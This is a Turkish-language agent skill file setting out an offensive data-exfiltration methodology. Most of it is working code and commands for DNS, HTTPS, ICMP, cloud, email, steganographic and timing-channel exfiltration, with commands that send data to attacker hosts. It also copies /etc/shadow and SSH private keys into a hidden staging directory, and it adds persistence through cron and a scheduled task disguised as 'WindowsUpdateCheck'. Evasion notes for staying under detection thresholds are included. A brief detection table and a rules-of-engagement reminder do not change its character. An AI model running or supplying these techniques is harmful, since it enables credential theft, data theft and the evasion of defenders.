---
name: offensive-data-exfiltration
description: "DNS sızdırma (dnscat2, iodine, dns2tcp), HTTPS tünelleme (domain fronting, CDN istismarı, meşru servis kanalları), ICMP tünelleme (icmpsh, ptunnel-ng), bulut depolama dead drop'ları (S3 presigned URL'ler, Azure Blob SAS token'ları, GCS signed URL'ler), e-posta tabanlı exfil (SMTP, EWS, draft yöntemi), steganografi (görsel, ses, doküman meta verisi), kodlama/şifreleme (base64 parçalama, XOR, AES), gizli kanallar (özel protokol tünelleme, HTTP header kodlama, zamanlama kanalları) ve veri hazırlama/paketleme (sıkıştırma, bölme, şifreleme) kapsayan yoğun metodoloji. Araçlar: dnscat2, iodine, dns2tcp, PacketWhisper, chisel, stunnel, icmpsh, ptunnel-ng, steghide, zsteg, OpenStego. MITRE ATT&CK: T1048 (Exfiltration Over Alternative Protocol), T1041 (Exfiltration Over C2 Channel), T1567 (Exfiltration Over Web Service), T1029 (Scheduled Transfer), T1030 (Data Transfer Size Limits), T1132 (Data Encoding), T1001 (Data Obfuscation). …"
---

# Veri Sızdırma -- Saldırı Metodolojisi

## Hızlı Akış

1. **Hedef veriyi envanterleyin.** Dosyaları, veritabanlarını, kimlik bilgilerini haritalandırın. Hacmi ve sınıflandırmayı değerlendirin.
2. **Hazırlayın (staging).** Kontrollü bir dizine kopyalayın. Gereksiz meta verileri temizleyin ve tekilleştirin (deduplicate).
3. **Sıkıştırın ve bölün.** Tar/zip yapın, sonra kanalınız için parçalara ayırın (DNS < 253 bayt/label; HTTPS MB'ları tolere eder).
4. **Şifreleyin.** Her parçayı AES-256-GCM veya ChaCha20 ile şifreleyin. Asla düz metin (plaintext) sızdırmayın.
5. **Kanalı seçin.** DNS (yalnızca 53. port), HTTPS (web'e izin varsa), ICMP (ping'e izin varsa), bulut (SaaS erişimi).
6. **İletin.** Gizlilik için yavaş damla (slow-drip); kısa bir zaman penceresi varsa patlama (burst) yöntemi. Taban trafik oranlarına uyun.
7. **Alımı doğrulayın.** Alıcı uçta SHA-256'yı yeniden hesaplayıp kaynak manifestosuyla karşılaştırın.
8. **Temizlik.** Staging alanını, geçici dosyaları, bırakılan araçları ve zamanlanmış görevleri güvenli biçimde silin.

---

## DNS Sızdırma

MITRE: T1048.003 -- Exfiltration Over Alternative Protocol: DNS

### dnscat2

```bash
# Server -- set NS record for exfil.yourdomain.com -> your_server_ip first
ruby dnscat2.rb exfil.yourdomain.com --secret=YourSharedSecret

# Client on target
./dnscat --dns=domain:exfil.yourdomain.com --secret=YourSharedSecret

# Server console -- file transfer
session -i 1
download /etc/shadow /tmp/loot/shadow
```

```bash
# Force CNAME queries to avoid TXT-based detection
./dnscat --dns="domain=exfil.yourdomain.com,type=CNAME" --secret=YourSharedSecret
```

### iodine Tünelleme

```bash
# Server (authoritative NS)
iodined -f -c -P ExfilPassword 10.0.0.1 tunnel.yourdomain.com

# Client -- creates dns0 interface at 10.0.0.2
iodine -f -P ExfilPassword tunnel.yourdomain.com
scp /tmp/staged.tar.enc attacker@10.0.0.1:/loot/
```

### dns2tcp

```bash
# Server (/etc/dns2tcpd.conf): domain = exfil.yourdomain.com, resources = ssh:127.0.0.1:22
dns2tcpd -f /etc/dns2tcpd.conf

# Client -- tunnel SSH over DNS
dns2tcpc -r ssh -z exfil.yourdomain.com -l 2222 -d 1
ssh -p 2222 attacker@127.0.0.1
```

### TXT/CNAME Kayıt Kodlaması

```python
import base64, dns.resolver

def dns_exfil(data, domain, chunk_size=60):
    encoded = base64.b32encode(data).decode()
    for seq, i in enumerate(range(0, len(encoded), chunk_size)):
        query = f"{seq}.{encoded[i:i+chunk_size]}.data.{domain}"
        try: dns.resolver.resolve(query, "TXT")
        except Exception: pass  # data is in the query itself
```

### Yavaş Damla (Slow-Drip) DNS

```python
import random, time, base64, dns.resolver

def slow_drip_exfil(data, domain, min_delay=30, max_delay=120):
    encoded = base64.b32encode(data).decode()
    for seq, i in enumerate(range(0, len(encoded), 60)):
        query = f"{seq}.{encoded[i:i+60]}.d.{domain}"
        try: dns.resolver.resolve(query, "A")
        except Exception: pass
        time.sleep(random.uniform(min_delay, max_delay))
```

PacketWhisper, bir sunucunuz olmadan DNS üzerinden veri sızdırır -- veriyi PCAP'tan yakalanan sorgular olarak kodlar: `python3 packetwhisper.py --mode transmit --file loot.enc --cipher_num 1`.

---

## HTTPS Tünelleme

MITRE: T1041 -- Exfiltration Over C2 Channel; T1071.001 -- Web Protocols

### stunnel

Sunucu, 8080 portundaki bir listener'ı 443 üzerinden TLS'e sarar. İstemci: `stunnel -c -d 127.0.0.1:9090 -r attacker.com:443`, ardından `cat /tmp/staged.tar.enc | ncat 127.0.0.1 9090`.

### CDN Üzerinden Domain Fronting

```bash
# Outer SNI = legitimate-site.azureedge.net; inner Host = your collection server
curl -s -H "Host: your-collection.azureedge.net" \
    --data-binary @/tmp/staged.tar.enc https://legitimate-site.azureedge.net/upload

# chisel full tunnel behind CDN
chisel server --port 443 --reverse --auth user:pass  # server side
chisel client --header "Host: your-collection.azureedge.net" \
    https://legitimate-cdn-domain.com R:socks         # client side
```

### Meşru Servis İstismarı

```bash
# Slack webhook
curl -X POST -H 'Content-type: application/json' \
    --data "{\"text\":\"$(base64 /tmp/chunk_001.enc)\"}" \
    https://hooks.slack.com/services/T00/B00/XXX
```

```python
# GitHub Gist -- private gist per chunk
import requests, base64
def gist_exfil(data, token):
    requests.post("https://api.github.com/gists",
        json={"public": False, "files": {"d.txt": {"content": base64.b64encode(data).decode()}}},
        headers={"Authorization": f"token {token}"})
```

```powershell
# Pastebin API from Windows
$data = [Convert]::ToBase64String([IO.File]::ReadAllBytes("C:\staged\data.enc"))
Invoke-RestMethod -Uri "https://pastebin.com/api/api_post.php" -Method POST -Body @{
    api_dev_key="KEY"; api_option="paste"; api_paste_code=$data; api_paste_private="2"}
```

---

## ICMP Tünelleme

MITRE: T1048.003 -- Non-Application Layer Protocol

### icmpsh

```bash
# Attacker
sysctl -w net.ipv4.icmp_echo_ignore_all=1
python3 icmpsh_m.py attacker_ip target_ip
```

Hedef (Windows): `icmpsh.exe -t attacker_ip -d 500 -b 30 -s 128`

### ptunnel-ng

```bash
ptunnel-ng -r0.0.0.0 -R22                              # server (attacker)
ptunnel-ng -p attacker_ip -l 2222 -r 127.0.0.1 -R 22   # client (target)
scp -P 2222 /tmp/staged.tar.enc attacker@127.0.0.1:/loot/
```

### Ham ICMP Gömmesi

```python
import struct, socket

def icmp_exfil(data, dest_ip, chunk_size=48):
    sock = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_ICMP)
    for seq, i in enumerate(range(0, len(data), chunk_size)):
        chunk = data[i:i+chunk_size]
        hdr = struct.pack("!BBHHH", 8, 0, 0, 0x1337, seq)
        pkt = hdr + chunk
        s = sum(struct.unpack("!%dH" % (len(pkt)//2), pkt[:len(pkt)&~1]))
        if len(pkt) % 2: s += pkt[-1] << 8
        s = (s >> 16) + (s & 0xFFFF); s += s >> 16
        hdr = struct.pack("!BBHHH", 8, 0, ~s & 0xFFFF, 0x1337, seq)
        sock.sendto(hdr + chunk, (dest_ip, 0))
    sock.close()
```

Payload'ları standart ping'e uyması için 64 baytın altında tutun. Daha büyük payload'lar verim artırır ama IDS tetikler.

---

## Bulut Depolama Dead Drop'ları

MITRE: T1567.002 -- Exfiltration to Cloud Storage

### S3 Presigned URL'ler

```python
import boto3
def s3_upload_url(bucket, key, expiry=3600):
    return boto3.client("s3").generate_presigned_url(
        "put_object", Params={"Bucket": bucket, "Key": key}, ExpiresIn=expiry)
```

```bash
curl -X PUT -T /tmp/staged.tar.enc "https://bucket.s3.amazonaws.com/drop/d.enc?X-Amz-Algorithm=..."
```

### Azure Blob SAS Token'ları

```powershell
$ctx = New-AzStorageContext -StorageAccountName "exfilacct" -StorageAccountKey "..."
$sas = New-AzStorageBlobSASToken -Container "drops" -Blob "d.enc" -Permission w `
    -ExpiryTime (Get-Date).AddHours(2) -Context $ctx
Invoke-RestMethod -Uri "https://exfilacct.blob.core.windows.net/drops/d.enc$sas" `
    -Method PUT -Headers @{"x-ms-blob-type"="BlockBlob"} -InFile "C:\staged\data.enc"
```

### GCS Signed URL'ler

```python
from google.cloud import storage
import datetime
def gcs_upload_url(bucket_name, blob_name, minutes=60):
    blob = storage.Client().bucket(bucket_name).blob(blob_name)
    return blob.generate_signed_url(version="v4", method="PUT",
        expiration=datetime.timedelta(minutes=minutes), content_type="application/octet-stream")
```

Presigned URL'ler hedefte kimlik bilgisi gerektirmez. Kullanımlar arasında bucket'ları rotasyonla değiştirin.

---

## E-Posta Tabanlı Sızdırma

MITRE: T1048.002 -- Asymmetric Encrypted Non-C2 Protocol

### SMTP

```python
import smtplib
from email.mime.base import MIMEBase
from email.mime.multipart import MIMEMultipart
from email import encoders

def smtp_exfil(filepath, server, from_addr, to_addr, password):
    msg = MIMEMultipart(); msg["From"]=from_addr; msg["To"]=to_addr; msg["Subject"]="Q3 Report"
    with open(filepath, "rb") as f:
        part = MIMEBase("application", "octet-stream"); part.set_payload(f.read())
    encoders.encode_base64(part)
    part.add_header("Content-Disposition", "attachment; filename=report.xlsx")
    msg.attach(part)
    with smtplib.SMTP_SSL(server, 465) as s: s.login(from_addr, password); s.send_message(msg)
```

### Exchange Web Services

```python
from exchangelib import Credentials, Account, FileAttachment, Message
def ews_exfil(filepath, email, password, recipient):
    account = Account(email, credentials=Credentials(email, password), autodiscover=True)
    with open(filepath, "rb") as f:
        att = FileAttachment(name="data.xlsx", content=f.read())
    m = Message(account=account, subject="Updated Spreadsheet", to_recipients=[recipient])
    m.attach(att); m.send()
```

### Draft Yöntemi

Veriyi taslaklara (drafts) depolayın -- ağdan hiçbir e-posta geçmez, gönderilmiş-posta kanıtı oluşmaz:

```python
from exchangelib import Account, Credentials, Message
def draft_exfil(data_b64, email, password):
    account = Account(email, credentials=Credentials(email, password), autodiscover=True)
    Message(account=account, subject="", body=data_b64, is_draft=True).save(account.drafts)
```

---

## Steganografi

MITRE: T1001.002 -- Data Obfuscation: Steganography

### Görsel

```bash
steghide embed -cf carrier.jpg -ef secret.enc -p "Pass" -f    # JPEG/BMP
steghide extract -sf carrier.jpg -p "Pass" -xf out.enc
zsteg carrier.png                                              # PNG analysis
openstego embed -mf secret.enc -cf cover.png -sf stego.png -p "Pass"
```

```python
from PIL import Image
import struct

def lsb_embed(cover_path, data, output_path):
    img = Image.open(cover_path); pixels = list(img.getdata())
    payload = struct.pack(">I", len(data)) + data
    bits = []
    for byte in payload:
        for i in range(7, -1, -1): bits.append((byte >> i) & 1)
    if len(bits) > len(pixels) * 3: raise ValueError("Payload too large")
    idx = 0; new_pixels = []
    for px in pixels:
        np = list(px)
        for c in range(min(3, len(np))):
            if idx < len(bits): np[c] = (np[c] & 0xFE) | bits[idx]; idx += 1
        new_pixels.append(tuple(np))
    out = Image.new(img.mode, img.size); out.putdata(new_pixels); out.save(output_path)
```

### Ses

```python
import wave, struct

def wav_lsb_embed(cover_wav, data, output_wav):
    with wave.open(cover_wav, "rb") as w:
        params = w.getparams(); frames = bytearray(w.readframes(w.getnframes()))
    payload = struct.pack(">I", len(data)) + data
    bits = []
    for byte in payload:
        for i in range(7, -1, -1): bits.append((byte >> i) & 1)
    for i, bit in enumerate(bits): frames[i] = (frames[i] & 0xFE) | bit
    with wave.open(output_wav, "wb") as w: w.setparams(params); w.writeframes(bytes(frames))
```

### Doküman Meta Verisi

```bash
exiftool -Comment="$(base64 secret.enc)" carrier.jpg          # EXIF embed
cat carrier.jpg secret.enc > output.jpg                        # append after FFD9
```

```python
from PyPDF2 import PdfReader, PdfWriter
def pdf_metadata_exfil(pdf_path, data_b64, output_path):
    reader = PdfReader(pdf_path); writer = PdfWriter()
    for page in reader.pages: writer.add_page(page)
    chunks = [data_b64[i:i+1000] for i in range(0, len(data_b64), 1000)]
    writer.add_metadata({f"/Custom{i:04d}": c for i, c in enumerate(chunks)})
    with open(output_path, "wb") as f: writer.write(f)
```

---

## Kodlama ve Şifreleme

### Base64 / Hex / Base32 Parçalama

```bash
base64 -w0 staged.tar.gz | fold -w 60 > /tmp/chunks.txt      # base64 chunks
xxd -p staged.enc > staged.hex                                 # hex for DNS labels
python3 -c "import base64; print(base64.b32encode(open('staged.enc','rb').read()).decode())"
```

### XOR

```python
def xor_encrypt(data, key):
    kb = key.encode() if isinstance(key, str) else key
    return bytes(b ^ kb[i % len(kb)] for i, b in enumerate(data))
```

### AES-256-GCM

```python
from Crypto.Cipher import AES
from Crypto.Random import get_random_bytes
import hashlib

def aes_encrypt_file(infile, outfile, password):
    salt = get_random_bytes(16)
    key = hashlib.pbkdf2_hmac("sha256", password.encode(), salt, 100000)
    cipher = AES.new(key, AES.MODE_GCM)
    with open(infile, "rb") as f: pt = f.read()
    ct, tag = cipher.encrypt_and_digest(pt)
    with open(outfile, "wb") as f: f.write(salt + cipher.nonce + tag + ct)

def aes_decrypt_file(infile, outfile, password):
    with open(infile, "rb") as f: d = f.read()
    key = hashlib.pbkdf2_hmac("sha256", password.encode(), d[:16], 100000)
    pt = AES.new(key, AES.MODE_GCM, nonce=d[16:32]).decrypt_and_verify(d[48:], d[32:48])
    with open(outfile, "wb") as f: f.write(pt)
```

```bash
openssl enc -aes-256-cbc -salt -pbkdf2 -in data.tar.gz -out data.enc -pass pass:Key
```

---

## Gizli Kanallar (Covert Channels)

### HTTP Header Kodlaması

```python
import base64, urllib.request

def http_header_exfil(data, url, chunk_size=256):
    encoded = base64.b64encode(data).decode()
    for seq, i in enumerate(range(0, len(encoded), chunk_size)):
        req = urllib.request.Request(url)
        req.add_header("X-Request-ID", f"{seq:06d}")
        req.add_header("X-Correlation-Token", encoded[i:i+chunk_size])
        try: urllib.request.urlopen(req)
        except Exception: pass
```

### chisel SOCKS Tüneli

```bash
chisel server --port 8443 --reverse --tls-key server.key --tls-cert server.crt
chisel client --header "User-Agent: Mozilla/5.0" https://server:8443 R:9050:socks
curl --socks5 127.0.0.1:9050 -X PUT -T /tmp/staged.enc http://collector/upload
```

### IP ID Alanı Kodlaması

```python
from scapy.all import IP, TCP, send
def ip_id_exfil(data, dest_ip, port=80):
    for i, byte in enumerate(data):
        send(IP(dst=dest_ip, id=byte)/TCP(dport=port, sport=12345+i, flags="S"), verbose=False)
```

### Zamanlama Kanalları

```python
import time, socket

def timing_exfil(data, dest_ip, dest_port, bit_time=0.1):
    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    sock.connect((dest_ip, dest_port))
    for byte in data:
        for i in range(7, -1, -1):
            bit = (byte >> i) & 1
            time.sleep(bit_time * 2 if bit else bit_time)
            sock.send(b"\x00")
    sock.close()
```

Zamanlama kanalları: saniyede bit düzeyinde verim, neredeyse saptanamaz. Yalnızca anahtarlar ve şifreler için kullanın.

---

## Veri Hazırlama (Staging)

MITRE: T1074.001 -- Local Data Staging; T1029 -- Scheduled Transfer; T1030 -- Data Transfer Size Limits

### Linux Hattı

```bash
mkdir -p /tmp/.cache/updates
cp /etc/shadow /home/*/.ssh/id_rsa /tmp/.cache/updates/ 2>/dev/null
tar czf /tmp/.cache/updates/pkg.tar.gz -C /tmp/.cache/updates .
openssl enc -aes-256-cbc -salt -pbkdf2 -in /tmp/.cache/updates/pkg.tar.gz \
    -out /tmp/.cache/updates/pkg.enc -pass pass:EngagementKey
split -b 65536 /tmp/.cache/updates/pkg.enc /tmp/.cache/updates/chunk_
sha256sum /tmp/.cache/updates/chunk_* > /tmp/.cache/updates/manifest.sha256
```

### Windows Hattı

```powershell
$s = "$env:LOCALAPPDATA\Microsoft\Windows\WebCache\V01"
New-Item -ItemType Directory -Force -Path $s | Out-Null
Copy-Item "C:\Users\*\Documents\*.docx","C:\Users\*\.ssh\*" $s -Force 2>$null
Compress-Archive -Path "$s\*" -DestinationPath "$s\update.zip" -Force
# Encrypt with .NET AES, prepend IV to ciphertext, split into 64KB chunks
```

### Zamanlanmış Aktarım

```bash
# Cron -- one chunk every 30 min during business hours
(crontab -l 2>/dev/null; echo "*/30 8-17 * * 1-5 /tmp/.cache/exfil.sh") | crontab -
```

```powershell
$action = New-ScheduledTaskAction -Execute "powershell.exe" `
    -Argument "-WindowStyle Hidden -File C:\staged\exfil.ps1"
$trigger = New-ScheduledTaskTrigger -Once -At (Get-Date) `
    -RepetitionInterval (New-TimeSpan -Minutes 30)
Register-ScheduledTask -TaskName "WindowsUpdateCheck" -Action $action -Trigger $trigger
```

---

## Tespit / Savunmacı Bakış Açısı

| Teknik      | Tespit Sinyali                                                                 | Savunmacı Aracı                              |
|-------------|----------------------------------------------------------------------------------|----------------------------------------------|
| DNS exfil   | Yüksek sorgu hacmi, uzun label'lar, yüksek entropi, olağandışı kayıt türleri     | Passive DNS, Zeek dns.log, entropi skorlaması|
| HTTPS tünel | Kalıcı TLS, beaconing, JA3 uyuşmazlığı, SNI/Host uyuşmazlığı                      | TLS inceleme, JA3 parmak izi, NetFlow        |
| ICMP tünel  | Büyük payload'lar, yüksek ICMP hacmi, standart dışı payload verisi               | IDS payload kuralları, Zeek conn.log         |
| Bulut dead drop | İç sunuculardan tanıdık olmayan bulut uçlarına PUT                            | CASB, proxy logları, bulut API izleme        |
| E-posta exfil | Büyük/şifreli ekler, olağandışı alıcılar, taslak hacmi                           | DLP gateway, Exchange denetim logları        |
| Steganografi| Entropi anomalileri, marker'lar sonrası eklenmiş veri, stego imzaları            | StegExpose, file carving                     |
| Gizli kanallar | Anormal header'lar, düzensiz zamanlama, standart dışı protokol                | DPI, protokol anomalisi, ML trafik analizi   |

### Kaçınma Notları

- DNS sorgu hızını taban hatta uydurun; TXT/NULL kayıtları yerine A/AAAA'yı tercih edin.
- Tarayıcıyla eşleşen JA3 parmak izleri kullanın; curl'un TLS imzası ayırt edicidir.
- ICMP payload'larını 64 baytın altında tutun. Bulut bucket'larını rotasyonla değiştirin. Yoğun saatlerde aktarın.

---

## Tatbikat Cheat Sheet'i

| Senaryo            | Kanal                | Araç                      | Notlar                                    |
|--------------------|----------------------|---------------------------|-------------------------------------------|
| Yalnızca 53. port  | DNS tüneli           | iodine, dnscat2           | Yavaş; gizlilik için slow-drip            |
| DNS, altyapı yok   | DNS sorgu kodlaması  | PacketWhisper             | Kimliklendirilmiş NS gerekmez             |
| Web erişimi        | HTTPS                | chisel, curl              | En hızlı; trafiğe karışır                 |
| Domain filtreleme  | Domain fronting      | curl + CDN                | CDN fronting'e izin vermeli               |
| Ping izinli        | ICMP                 | ptunnel-ng, icmpsh        | Sınırlı BW; anahtarlar/kimlik bilgileri   |
| Bulut erişimi      | Dead drop            | S3/Azure/GCS URL'leri     | İstemci aracı gerekmez                    |
| E-posta mevcut     | SMTP/EWS/draft       | smtplib, exchangelib      | Draft = gönderi kanıtı yok                |
| İçerik incelemesi  | Stego + HTTPS        | steghide + curl           | Taşıyıcı normal görünmeli                 |
| Aşırı izleme       | Zamanlama kanalı     | Özel Python               | Bit/s; neredeyse saptanamaz               |
| Tek dosya < 1MB    | DNS TXT              | Özel betik                | Bırakılacak araç yok                      |
| Büyük veri > 1GB   | HTTPS veya bulut     | chisel, presigned URL     | Günlük parçalar                           |

### Exfil Öncesi Kontrol Listesi

- Exfil'in RoE'ye göre kapsamda olduğunu doğrulayın
- Çıkış kanallarını belirleyin; masum görünen bir dizinde staging yapın
- Sıkıştırın, şifreleyin (en az AES-256), kanal boyutuna uygun parçalara bölün
- SHA-256 manifestosu üretin; önce canary dosyasıyla deneyin
- Tespit eşiklerinin altında hız belirleyin; alım ve bütünlüğü doğrulayın
- Staging alanını ve araçları güvenli biçimde silin; exfil zincirini rapor için belgeleyin

---

## Temel Kaynaklar

- MITRE ATT&CK Exfiltration (TA0010): https://attack.mitre.org/tactics/TA0010/
- T1048, T1041, T1567, T1029, T1030, T1132, T1001
- dnscat2: https://github.com/iagox86/dnscat2
- iodine: https://github.com/yarrick/iodine
- dns2tcp: https://github.com/alex-sector/dns2tcp
- chisel: https://github.com/jpillora/chisel
- ptunnel-ng: https://github.com/lnslbrty/ptunnel-ng
- icmpsh: https://github.com/bdamele/icmpsh
- steghide: https://steghide.sourceforge.net/
- PacketWhisper: https://github.com/TryCatchHCF/PacketWhisper
- OpenStego: https://www.openstego.com/
- zsteg: https://github.com/zed-0xff/zsteg
